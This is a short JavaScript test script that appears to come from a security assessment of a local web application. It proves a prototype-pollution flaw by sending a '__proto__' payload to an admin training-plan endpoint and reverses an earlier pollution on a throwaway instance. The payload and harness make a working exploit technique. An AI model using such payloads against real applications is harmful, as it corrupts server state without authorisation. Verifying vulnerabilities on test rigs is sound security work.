/* sec001-restore.mjs — prove the mechanism by REVERSING it: set Object.prototype.off=false
 * via the same vector; assignments should return. Also un-corrupts the throwaway rig. */
const SITE = process.env.SITE || "http://127.0.0.1:8888";
function jar() {
  let c = "";
  return {
    async call(a, p = {}) { const r = await fetch(`${SITE}/api`, { method: "POST", headers: { "Content-Type": "text/plain;charset=utf-8", ...(c ? { cookie: c } : {}) }, body: JSON.stringify({ action: a, ...p }) }); const sc = r.headers.get("set-cookie") || ""; const m = /bsi_sess=([^;]*)/.exec(sc); if (m) c = `bsi_sess=${m[1]}`; let b; try { b = await r.json(); } catch { b = {}; } return b; },
    async raw(s) { const r = await fetch(`${SITE}/api`, { method: "POST", headers: { "Content-Type": "text/plain;charset=utf-8", ...(c ? { cookie: c } : {}) }, body: s }); let b; try { b = await r.json(); } catch { b = {}; } return b; },
  };
}
const s = jar();
await s.call("login", { username: "director@wisc.edu", password: "local-demo-1", geo: { country: "US" } });
const st = await s.call("noticeState", {}); if (st.outstanding) await s.call("acceptNotice", {});
const n = async (u) => ((await s.call("trainingPlan", { username: u })).assigned || []).length;
console.log("before restore  member/peerb:", await n("member@wisc.edu"), await n("peerb@wisc.edu"));
await s.raw('{"action":"adminSaveTrainingPlan","plan":{"__proto__":{"off":false}}}');
console.log("after  off=false member/peerb:", await n("member@wisc.edu"), await n("peerb@wisc.edu"), "(assignments returning proves it was Object.prototype.off globally)");
